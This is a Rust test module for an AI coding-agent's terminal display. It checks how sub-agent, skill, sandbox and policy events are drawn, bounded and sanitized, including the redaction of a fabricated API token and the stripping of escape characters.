    fn every_kernel_event_is_drawn_or_silent_by_choice() {
        const SILENT: [&str; 19] = [
            "steer_applied",
            "goal_state",
            "bg_state",
            // State only: the strip, the panel, the cost or the input queue shows it.
            "turn_start",
            "task_start",
            "provider_usage",
            "subagent_progress",
            "tool_progress",
            // Silent for the bare event below; drawn when it has something to say.
            "spawn_decision",
            "command_reply",
            "plan",
            "input_ack",
            "message_delta",
            "message_delta_reset",
            "heartbeat",
            "policy_evaluated",
            "budget_charge",
            "plan_step_status",
            "turn_files",
        ];
        let source = include_str!("../../chela-transport/src/lib.rs");
        let body = source
            .split_once("fn type_name(&self)")
            .expect("type_name")
            .1;
        let body = body.split_once("\n    }").expect("its end").0;
        let names: Vec<&str> = body
            .lines()
            .filter_map(|l| l.split_once("=> \"")?.1.split('"').next())
            .collect();
        assert!(names.len() > 50, "{names:?}");
        assert_eq!(names.len(), body.matches("Self::").count());
        for name in &names {
            let event = json!({ "type": name }).to_string();
            let rows = line(&event, &mut Live::default());
            assert_ne!(plain(&rows), format!("[{name}]"), "{name} is not handled");
            assert_eq!(rows.is_empty(), SILENT.contains(name), "{name}");
        }
    }

    #[cfg(unix)]
    fn assert_round_trip(code: &str, reason: &str, label: &str) {
        use std::io::Write;
        use std::sync::{Arc, Mutex};

        #[derive(Clone, Default)]
        struct Recorder(Arc<Mutex<Vec<u8>>>);
        impl Write for Recorder {
            fn write(&mut self, buf: &[u8]) -> std::io::Result<usize> {
                self.0.lock().expect("lock").extend_from_slice(buf);
                Ok(buf.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }

        let recorder = Recorder::default();
        let emitter = chela_transport::StreamEmitter::new(Box::new(recorder.clone()), "test-agent");
        emitter
            .emit(&chela_transport::Event::CompactNotice {
                code: code.to_string(),
                reason: Some(reason.to_string()),
                trigger: "auto".to_string(),
            })
            .expect("emit");
        let wire = String::from_utf8(recorder.0.lock().expect("lock").clone()).expect("utf8");
        let first = wire.lines().next().expect("a line");
        let mut live = Live::default();
        let out = line(first, &mut live);
        assert_eq!(out.len(), 1, "the notice must be exactly one row");
        let text = plain(&out);
        assert!(
            text.contains(&format!("{label} — {reason}")),
            "{code}: label or reason lost across the real wire format: {text}"
        );
    }

    fn run_states(live: &Live) -> Vec<(&str, &str, bool)> {
        let runs = live.agent_runs.iter();
        runs.map(|r| (r.call_id.as_str(), r.state.as_str(), r.running))
            .collect()
    }

    /// #468 V9: the `subagent_*` events keep the panel's runs: a start adds one, a progress
    /// sets its counts and seconds, an end its status and seconds. An event for a run that
    /// is unknown or already ended changes nothing.
    #[test]
    fn agent_runs_follow_the_subagent_events() {
        let _g = display_test_lock();
        let mut live = Live::default();
        let start = |id: &str, kind: &str| {
            format!(
                r#"{{"type":"subagent_start","call_id":"{id}","subagent_type":"{kind}","model":"some/model","child_agent_id":"x"}}"#
            )
        };
        line(&start("c1", "Explore"), &mut live);
        line(&start("c2", "code-reviewer"), &mut live);
        assert_eq!(
            run_states(&live),
            [("c1", "running", true), ("c2", "running", true)]
        );
        let first = &live.agent_runs[0];
        assert_eq!(
            (first.kind.as_str(), first.model.as_str()),
            ("Explore", "some/model")
        );
        assert_eq!((first.work.as_str(), first.secs), ("", None));
        let quiet = line(
            r#"{"type":"subagent_progress","call_id":"c1","state":"running","tools":7,"last_tool_kind":"command","elapsed_secs":12.4}"#,
            &mut live,
        );
        assert!(quiet.is_empty(), "a progress adds no transcript row");
        let first = &live.agent_runs[0];
        assert_eq!(
            (first.work.as_str(), first.secs),
            ("7 tools · command", Some(12.4))
        );
        assert_eq!(live.agent_runs[1].work, "", "only c1 moved");
        line(
            r#"{"type":"subagent_progress","call_id":"c2","state":"running","tools":1,"last_tool_kind":"read","elapsed_secs":2}"#,
            &mut live,
        );
        assert_eq!(live.agent_runs[1].work, "1 tool · read");
        line(
            r#"{"type":"subagent_end","call_id":"c2","status":"timeout","duration_secs":4.2}"#,
            &mut live,
        );
        assert_eq!(
            run_states(&live),
            [("c1", "running", true), ("c2", "timeout", false)]
        );
        assert_eq!(live.agent_runs[1].secs, Some(4.2));
        assert_eq!(
            live.agent_runs[1].work, "1 tool · read",
            "the last count is kept"
        );
        assert_eq!(
            live.agents.len(),
            1,
            "the strip still counts the running one"
        );
        // Nothing reaches an ended or an unknown run, and absurd numbers are not taken.
        for late in [
            r#"{"type":"subagent_progress","call_id":"c2","tools":99,"last_tool_kind":"web","elapsed_secs":99}"#,
            r#"{"type":"subagent_end","call_id":"c2","status":"ok","duration_secs":1}"#,
            r#"{"type":"subagent_progress","call_id":"nobody","tools":3,"last_tool_kind":"web","elapsed_secs":1}"#,
            r#"{"type":"subagent_end","call_id":"nobody","status":"ok","duration_secs":1}"#,
            r#"{"type":"subagent_progress","call_id":"c1","tools":1e300,"last_tool_kind":"web","elapsed_secs":-5}"#,
            r#"{"type":"subagent_progress","call_id":"c1"}"#,
        ] {
            line(late, &mut live);
        }
        assert_eq!(
            run_states(&live),
            [("c1", "running", true), ("c2", "timeout", false)]
        );
        assert_eq!(live.agent_runs[1].secs, Some(4.2));
        let first = &live.agent_runs[0];
        assert_eq!(
            (first.work.as_str(), first.secs),
            ("7 tools · command", Some(12.4))
        );
        set_ascii(true);
        line(
            r#"{"type":"subagent_progress","call_id":"c1","tools":8,"last_tool_kind":"edit","elapsed_secs":14}"#,
            &mut live,
        );
        set_ascii(false);
        assert_eq!(live.agent_runs[0].work, "8 tools - edit");
        // A new process starts with no runs.
        line(r#"{"type":"process_start","model":"m"}"#, &mut live);
        assert!(live.agent_runs.is_empty());
    }

    /// #468 V9: every running sub-agent is kept and, of the ended ones, the last 20; the
    /// list stays bounded when a stream never ends its runs.
    #[test]
    fn agent_runs_keep_the_running_and_the_last_twenty_ended() {
        let mut live = Live::default();
        let start = |n: usize| {
            format!(
                r#"{{"type":"subagent_start","call_id":"c{n}","subagent_type":"t","model":"m"}}"#
            )
        };
        for n in 0..30 {
            line(&start(n), &mut live);
        }
        // c0 to c24 end; c25 to c29 keep running.
        for n in 0..25 {
            let end = format!(
                r#"{{"type":"subagent_end","call_id":"c{n}","status":"ok","duration_secs":1}}"#
            );
            line(&end, &mut live);
        }
        let ids = |live: &Live, running: bool| -> Vec<String> {
            let of = live.agent_runs.iter().filter(|r| r.running == running);
            of.map(|r| r.call_id.clone()).collect()
        };
        let want =
            |range: std::ops::Range<usize>| range.map(|n| format!("c{n}")).collect::<Vec<_>>();
        assert_eq!(ids(&live, false), want(5..25), "the 20 newest ended");
        assert_eq!(ids(&live, true), want(25..30), "every running one");
        for n in 100..400 {
            line(&start(n), &mut live);
        }
        assert_eq!(live.agent_runs.len(), 200);
        assert_eq!(live.agent_runs[199].call_id, "c399");
    }

    /// #468: a field of a sub-agent event is drawn as one sanitized and scrubbed line.
    #[test]
    fn agent_run_text_is_sanitized_and_scrubbed() {
        let _g = display_test_lock();
        let mut live = Live::default();
        let token = format!("sk-ant-{}", "a1B2".repeat(8));
        let start = serde_json::json!({
            "type": "subagent_start", "call_id": "c1",
            "subagent_type": "Ex\u{1b}[31mplore\nsecond", "model": format!("m {token}"),
        });
        line(&start.to_string(), &mut live);
        let progress = serde_json::json!({
            "type": "subagent_progress", "call_id": "c1", "tools": 2,
            "last_tool_kind": "web\u{202e}\n⚠️", "elapsed_secs": 1,
        });
        line(&progress.to_string(), &mut live);
        let end = serde_json::json!({
            "type": "subagent_end", "call_id": "c1", "status": format!("bad\u{7}\n{token}"),
        });
        line(&end.to_string(), &mut live);
        let run = &live.agent_runs[0];
        assert_eq!(run.kind, "Ex[31mplore");
        assert_eq!(run.model, "m [REDACTED:api-key]");
        assert_eq!(run.state, "bad");
        assert_eq!(run.work, "2 tools · web⟨U+202E⟩");
        assert_eq!(
            run.secs,
            Some(1.0),
            "an end without seconds keeps the last ones"
        );
    }

    /// #468: `process_start.agents` is read like the skills: a plain name, one description
    /// line, a short source; anything else is not listed.
    #[test]
    fn process_start_lists_the_agent_definitions() {
        let mut live = Live::default();
        let token = format!("sk-ant-{}", "a1B2".repeat(8));
        let start = serde_json::json!({
            "type": "process_start",
            "skills": [{"name": "hello", "source": "project_commands", "description": "hi"},
                       {"name": "not plain"}],
            "agents": [
                {"name": "Explore", "description": "Search agent\nsecond line", "source": "built-in"},
                {"name": "code-reviewer", "description": format!("a\u{1b}[31m {token}"), "source": "project"},
                {"name": "n".repeat(64), "description": "d".repeat(300), "source": "s".repeat(50)},
                {"name": "Code Reviewer", "description": "a blank in the name"},
                {"name": "red\u{1b}[31m"},
                {"name": token},
                {"name": "", "description": "no name"},
                {"description": "no name at all"},
                {"name": 7},
                "not an object",
                {"name": "bare"},
            ],
        });
        line(&start.to_string(), &mut live);
        let listed = |n: &str, d: &str, s: &str| (n.to_string(), d.to_string(), s.to_string());
        assert_eq!(live.skills, [listed("hello", "hi", "project_commands")]);
        assert_eq!(live.agent_defs.len(), 4, "{:?}", live.agent_defs);
        assert_eq!(
            live.agent_defs[0],
            listed("Explore", "Search agent", "built-in")
        );
        assert_eq!(
            live.agent_defs[1],
            listed("code-reviewer", "a[31m [REDACTED:api-key]", "project")
        );
        let (name, line_, source) = &live.agent_defs[2];
        let counts = [name, line_, source].map(|t| t.chars().count());
        assert_eq!(counts, [64, 200, 24]);
        assert_eq!(live.agent_defs[3], listed("bare", "", ""));
        let many: Vec<_> = (0..300)
            .map(|i| serde_json::json!({"name": format!("a{i}")}))
            .collect();
        let start = serde_json::json!({"type": "process_start", "agents": many});
        line(&start.to_string(), &mut live);
        assert_eq!(live.agent_defs.len(), 200);
        assert!(live.skills.is_empty(), "a new start replaces the lists");
        for none in [
            r#"{"type":"process_start"}"#,
            r#"{"type":"process_start","agents":"none"}"#,
        ] {
            line(none, &mut live);
            assert!(live.agent_defs.is_empty(), "{none}");
        }
    }

    /// #468: what the panel says about unchecked commands follows `policy`, `bash_override`
    /// and `confinement_active` as the README defines them; anything else says nothing.
    /// Review r1 M2: what is kept of a run is cut on arrival, whatever the stream sends, and
    /// the cut id still finds its run. L1: a start whose id is running adds no second run.
    #[test]
    fn agent_run_fields_are_cut_and_a_repeated_start_is_ignored() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let long = "x".repeat(5000);
        let start = serde_json::json!({
            "type": "subagent_start", "call_id": long, "subagent_type": long, "model": long,
        });
        line(&start.to_string(), &mut live);
        line(&start.to_string(), &mut live);
        assert_eq!(live.agent_runs.len(), 1, "the repeat is not a second run");
        let progress = serde_json::json!({
            "type": "subagent_progress", "call_id": long, "tools": 2, "last_tool_kind": long,
        });
        line(&progress.to_string(), &mut live);
        let run = &live.agent_runs[0];
        let cut = "x".repeat(64);
        let id = run_id(long.clone());
        assert_eq!((&run.call_id, &run.kind, &run.model), (&id, &cut, &cut));
        assert_eq!(id.chars().count(), 64);
        assert_eq!(run.work, format!("2 tools · {cut}"));
        let end = serde_json::json!({"type": "subagent_end", "call_id": long, "status": long});
        line(&end.to_string(), &mut live);
        let run = &live.agent_runs[0];
        assert_eq!((run.running, &run.state), (false, &cut));
        // The cut is by chars: Thai and emoji text keeps 64 of them, whole (review r2 L1).
        for wide in ["น้ำ", "⚠️", "日本"] {
            let (long, mut live) = (wide.repeat(100), Live::default());
            let start = serde_json::json!({
                "type": "subagent_start", "call_id": long, "subagent_type": long, "model": long,
            });
            line(&start.to_string(), &mut live);
            let end = serde_json::json!({"type": "subagent_end", "call_id": long, "status": long});
            line(&end.to_string(), &mut live);
            let run = &live.agent_runs[0];
            let cut: String = long.chars().take(64).collect();
            assert_eq!(
                (&run.call_id, &run.kind, &run.model),
                (&run_id(long.clone()), &cut, &cut)
            );
            assert_eq!((run.running, &run.state), (false, &cut), "{wide}");
        }
        // Ended, so the same id may start again, once.
        line(&start.to_string(), &mut live);
        line(&start.to_string(), &mut live);
        assert_eq!(live.agent_runs.len(), 2);
    }

    #[test]
    fn process_start_says_when_commands_run_unchecked() {
        let all = "no approval: policy allow-all runs commands unasked";
        let over = "unconfined: commands may run, by a policy override";
        for (fields, want) in [
            (r#""policy":"headless","confinement_active":true"#, ""),
            (r#""policy":"headless","confinement_active":false"#, ""),
            (r#""policy":"allow-all","confinement_active":false"#, all),
            (
                r#""policy":"allow-all","confinement_active":true,"bash_override":true"#,
                all,
            ),
            // 514-14: both facts are said, not only the allow-all one.
            (
                r#""policy":"allow-all","confinement_active":false,"bash_override":true"#,
                "no approval and unconfined: policy allow-all, and a policy override",
            ),
            (
                r#""policy":"headless","confinement_active":false,"bash_override":true"#,
                over,
            ),
            (r#""policy":"headless","bash_override":true"#, over),
            (
                r#""policy":"headless","confinement_active":true,"bash_override":true"#,
                "",
            ),
            (r#""policy":"headless","bash_override":false"#, ""),
            (r#""policy":"headless","bash_override":"true""#, ""),
            (r#""policy":"ALLOW-ALL""#, ""),
            (r#""model":"an older chela""#, ""),
        ] {
            let mut live = Live {
                unconfined: "left from the last start",
                ..Default::default()
            };
            line(
                &format!(r#"{{"type":"process_start",{fields}}}"#),
                &mut live,
            );
            assert_eq!(live.unconfined, want, "{fields}");
        }
    }

    /// T3: a long stdout never cuts the stderr block off whole; the sign stands at the cut, and
    /// no kept row is longer than `ROW_CHARS`.
    #[test]
    fn kept_output_keeps_room_for_stderr_and_bounds_each_line() {
        let _guard = display_test_lock();
        let out: Vec<String> = (0..500).map(|i| format!("out {i}")).collect();
        let doc = serde_json::json!({"stdout":out.join("\n"),"stderr":"bad 1\nbad 2\n"});
        let mut live = Live::default();
        run_tool(&mut live, "bash", doc, false, 200);
        let kept: Vec<String> = live
            .last_output
            .take()
            .expect("kept")
            .iter()
            .map(|r| plain(std::slice::from_ref(r)))
            .collect();
        assert_eq!(kept.len(), OUTPUT_ROWS + 1, "{}", kept.len());
        let cut = kept
            .iter()
            .position(|r| r.contains("more lines not shown"))
            .expect("sign");
        assert_eq!(kept[cut], "    … 303 more lines not shown");
        assert_eq!(kept[cut - 1], format!("    out {}", cut - 1));
        assert_eq!(&kept[cut + 1..], ["    stderr:", "    bad 1", "    bad 2"]);
        // A stderr longer than its share is cut at the end, and says so there.
        let err: Vec<String> = (0..300).map(|i| format!("bad {i}")).collect();
        let doc = serde_json::json!({"stdout":out.join("\n"),"stderr":err.join("\n")});
        run_tool(&mut live, "bash", doc, false, 200);
        let kept: Vec<String> = live
            .last_output
            .take()
            .expect("kept")
            .iter()
            .map(|r| plain(std::slice::from_ref(r)))
            .collect();
        assert_eq!(kept.len(), OUTPUT_ROWS + 2);
        let at = kept
            .iter()
            .position(|r| r == "    stderr:")
            .expect("stderr");
        assert_eq!(
            kept[at - 2..=at + 1],
            [
                "    out 149",
                "    … 350 more lines not shown",
                "    stderr:",
                "    bad 0"
            ]
        );
        assert_eq!(kept[kept.len() - 1], "    … 251 more lines not shown");
        // A line of any length is a bounded row, in the summary row and in the kept ones.
        let long = "y".repeat(5000);
        let doc =
            serde_json::json!({"stdout":format!("{long}\n{long}"),"returnCodeInterpretation":long});
        let row = plain(&run_tool(&mut live, "bash", doc, false, 200));
        let kept = plain(&live.last_output.take().expect("kept"));
        assert!(row.chars().count() < 1200, "{}", row.chars().count());
        assert!(row.ends_with(&format!(" · {}", "y".repeat(64))));
        let sign = "… 4000 more characters not shown";
        assert_eq!(
            kept.chars().count(),
            2 * (4 + ROW_CHARS + sign.chars().count())
        );
    }

    /// T7: a `model_switch` that names no model has no dangling arrow.
    #[test]
    fn model_switch_names_what_is_missing() {
        let mut live = Live::default();
        let row = line(r#"{"type":"model_switch","from":"a","to":""}"#, &mut live);
        assert_eq!(plain(&row), "  model a → (none named)");
        let row = line(r#"{"type":"model_switch","to":"b"}"#, &mut live);
        assert_eq!(plain(&row), "  model (none named) → b");
    }

    /// T9: the load of a skill the `skill` call just named is not a second row; any other is.
    #[test]
    fn a_skill_is_drawn_once() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let call = r#"{"type":"tool_call","id":"1","name":"skill","input":{"skill":"hello"}}"#;
        assert_eq!(plain(&line(call, &mut live)), "● skill hello");
        let loaded = r#"{"type":"skill_loaded","name":"hello"}"#;
        assert!(line(loaded, &mut live).is_empty());
        assert_eq!(
            plain(&line(loaded, &mut live)),
            "● skill hello",
            "the call is used up"
        );
        line(call, &mut live);
        let other = r#"{"type":"skill_loaded","name":"other"}"#;
        assert_eq!(plain(&line(other, &mut live)), "● skill other");
        assert!(
            line(loaded, &mut live).is_empty(),
            "only its own load uses the call"
        );
        line(call, &mut live);
        line(
            r#"{"type":"tool_call","id":"2","name":"bash","input":"{}"}"#,
            &mut live,
        );
        assert_eq!(
            plain(&line(loaded, &mut live)),
            "● skill hello",
            "a later call clears it"
        );
    }

    #[test]
    fn sandbox_start_rows_follow_command_availability() {
        #[rustfmt::skip]
        let cases = [ // bash, policy confinement, notice, failed, ran confined, legacy override
            (Some("confined"), Some(true), "sandbox_default", false, true, false),
            (Some("off"), Some(false), "bash_unavailable", true, false, false),
            (Some("confined"), Some(false), "sandbox_confinement_downgraded", false, true, false),
            (Some("off"), Some(false), "sandbox_confinement_downgraded", false, false, false),
            (Some("off"), Some(false), "sandbox_unavailable", true, false, false),
            (None, Some(false), "", false, true, true),
            (Some("off"), None, "", false, true, true),
        ];
        for policy in ["headless", "allow-all"] {
            for (bash, active, notice, failed, boxed, open) in cases {
                let start = json!({"type":"process_start", "sandbox":"workspace-write",
                    "sandbox_default": notice != "sandbox_unavailable", "bash_override":true,
                    "policy":policy, "confinement_active":active, "bash":bash});
                let mut live = Live::default();
                line(&start.to_string(), &mut live);
                let all = policy == "allow-all" && (active.is_none() || bash != Some("off"));
                assert_eq!(live.policy_allow_all, Some(all), "{start}");
                assert_eq!(live.unconfined.contains("unconfined:"), open, "{start}");
                let unasked = live.unconfined.contains("runs commands unasked");
                assert_eq!(unasked, all && !open, "{start}");
                let note = json!({"type":"error", "code":notice, "message":"Changed wording"});
                line(&note.to_string(), &mut live);
                if notice == "sandbox_confinement_downgraded" && bash == Some("off") {
                    line(r#"{"type":"error","code":"bash_unavailable"}"#, &mut live);
                }
                assert_eq!(live.sandbox_failed, failed, "{start}, {note}");
                let hint =
                    closing_hint(Some(2), "", "m", (live.sandboxed.unwrap(), failed)).unwrap();
                assert_eq!(live.sandboxed, Some(boxed), "{start}");
                assert_eq!(hint.contains("ran in a sandbox"), boxed, "{start}, {note}");
                assert_eq!(hint.contains("could not start"), failed, "{start}, {note}");
            }
        }
    }

    /// 571-a: after the default sandbox could not start, the hint does not send the user to
    /// `--sandbox workspace-write`; only chela's own notice for it counts.
    #[test]
    fn closing_hint_follows_a_sandbox_that_could_not_start() {
        let mut live = Live::default();
        let notice = |live: &mut Live, code: &str, text: &str| {
            let event =
                serde_json::json!({"type":"error","code":code,"fatal":false,"message":text});
            line(&event.to_string(), live);
        };
        notice(
            &mut live,
            "sandbox_default",
            "Could not start the sandbox: x",
        );
        notice(
            &mut live,
            "provider_error",
            "Could not start the sandbox: x",
        );
        notice(&mut live, "bash_unavailable", "Commands are off.");
        assert!(!live.sandbox_failed);
        notice(
            &mut live,
            "bash_unavailable",
            "Commands are off. Could not start the sandbox: no namespaces",
        );
        assert!(live.sandbox_failed);
        let hint = closing_hint(Some(2), "", "m", (false, live.sandbox_failed)).unwrap();
        assert_eq!(hint, "denied by policy, and the sandbox could not start here — the other restart option is --policy allow-all (see /help)");
        line(r#"{"type":"process_start"}"#, &mut live);
        assert!(
            !live.sandbox_failed,
            "a new chela starts with no failed sandbox"
        );
        // The other restart option is named, in a session that ran in a sandbox as well.
        let hint = closing_hint(Some(2), "", "m", (true, false)).unwrap();
        assert!(hint.ends_with("--policy allow-all (see /help)"), "{hint}");
        // A model token of any length is not pasted into the command.
        let long = "m".repeat(65);
        let hint = closing_hint(Some(2), "", &long, (false, false)).unwrap();
        assert!(!hint.contains("--model"), "{hint}");
    }

    /// T13: model text keeps every mark-like char as written; only the painter fences a row
    /// start (`fence_row`, pinned in main.rs).
    #[test]
    fn model_text_keeps_its_carets() {
        let _guard = display_test_lock();
        for ascii in [false, true] {
            set_ascii(ascii);
            let row = closing_row("denied by policy".into());
            assert_eq!(
                plain(&[row]),
                format!("{} denied by policy", closing_mark())
            );
            let said = r#"{"type":"message","text":"git reset HEAD^; 2^10; ^abc$ ▍"}"#;
            let shown = plain(&line(said, &mut Live::default())[..1]);
            assert_eq!(shown, "git reset HEAD^; 2^10; ^abc$ ▍");
        }
        set_ascii(false);
    }

    /// 507-8: a `process_start` that lists more than 200 skills or agents says it read 200.
    #[test]
    fn a_cut_skill_list_says_so() {
        let _guard = display_test_lock();
        let skills = |n: usize| {
            (0..n)
                .map(|i| serde_json::json!({"name":format!("s{i}")}))
                .collect::<Vec<_>>()
        };
        for (n, rows) in [(200, 1), (201, 2)] {
            let start = serde_json::json!({"type":"process_start","skills":skills(n)});
            let shown = line(&start.to_string(), &mut Live::default());
            assert_eq!(shown.len(), rows, "{n}");
        }
        let start =
            serde_json::json!({"type":"process_start","skills":skills(250),"agents":skills(201)});
        let shown = line(&start.to_string(), &mut Live::default());
        assert_eq!(
            plain(&shown[1..2]),
            "  … only the first 200 of 250 skills are listed"
        );
        assert_eq!(
            plain(&shown[2..]),
            "  … only the first 200 of 201 agents are listed"
        );
    }

    /// 514-6: two long ids that share their first 64 chars are two runs, each ended by its own.
    #[test]
    fn long_ids_with_one_start_are_separate_runs() {
        let _guard = display_test_lock();
        let (a, b) = (
            format!("{}a", "p".repeat(80)),
            format!("{}b", "p".repeat(80)),
        );
        let mut live = Live::default();
        for id in [&a, &b] {
            let start =
                serde_json::json!({"type":"subagent_start","call_id":id,"subagent_type":"t"});
            line(&start.to_string(), &mut live);
        }
        assert_eq!(live.agent_runs.len(), 2);
        assert!(live
            .agent_runs
            .iter()
            .all(|r| r.call_id.chars().count() == 64));
        let end = serde_json::json!({"type":"subagent_end","call_id":b,"status":"ok"});
        line(&end.to_string(), &mut live);
        assert_eq!(
            live.agent_runs
                .iter()
                .map(|r| r.running)
                .collect::<Vec<_>>(),
            [true, false]
        );
    }

    /// 514-9: the panel's 200 runs are a cut that says so, once, then at every 100th.
    #[test]
    fn a_cut_run_list_says_so() {
        let _guard = display_test_lock();
        let mut live = Live::default();
        let mut said = Vec::new();
        for n in 0..450 {
            let start = serde_json::json!({"type":"subagent_start","call_id":format!("c{n}"),"subagent_type":"t"});
            let rows = line(&start.to_string(), &mut live);
            if rows.len() > 1 {
                said.push((n, plain(&rows[1..])));
            }
        }
        let want = [(200, 1), (299, 100), (399, 200)];
        let said: Vec<(usize, String)> = said
            .into_iter()
            .map(|(n, t)| {
                (
                    n,
                    t.replace("  … the panel lists 200 agents: ", "")
                        .replace(" older not shown", ""),
                )
            })
            .collect();
        assert_eq!(
            said.iter()
                .map(|(n, t)| (*n, t.parse::<usize>().unwrap()))
                .collect::<Vec<_>>(),
            want,
            "{said:?}"
        );
        assert_eq!(live.agent_runs.len(), 200);
    }
}
